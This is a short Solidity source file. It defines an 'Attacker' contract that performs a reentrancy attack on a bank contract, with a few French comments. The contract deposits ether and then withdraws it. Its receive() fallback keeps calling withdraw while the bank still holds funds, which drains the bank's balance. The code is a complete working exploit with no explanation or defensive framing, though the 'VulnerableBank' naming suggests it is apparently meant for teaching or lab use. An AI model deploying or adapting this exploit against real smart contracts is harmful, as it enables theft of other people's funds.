// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerableBank {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

contract Attacker {
    IVulnerableBank public bank;
    uint256 public attackAmount;

    constructor(address _bank) {
        bank = IVulnerableBank(_bank);
    }

    function attack() external payable {
        attackAmount = msg.value;

        // dépôt initial
        bank.deposit{value: msg.value}();

        // premier retrait
        bank.withdraw(attackAmount);
    }

    receive() external payable {
        if (address(bank).balance >= attackAmount) {
            bank.withdraw(attackAmount);
        }
    }
}
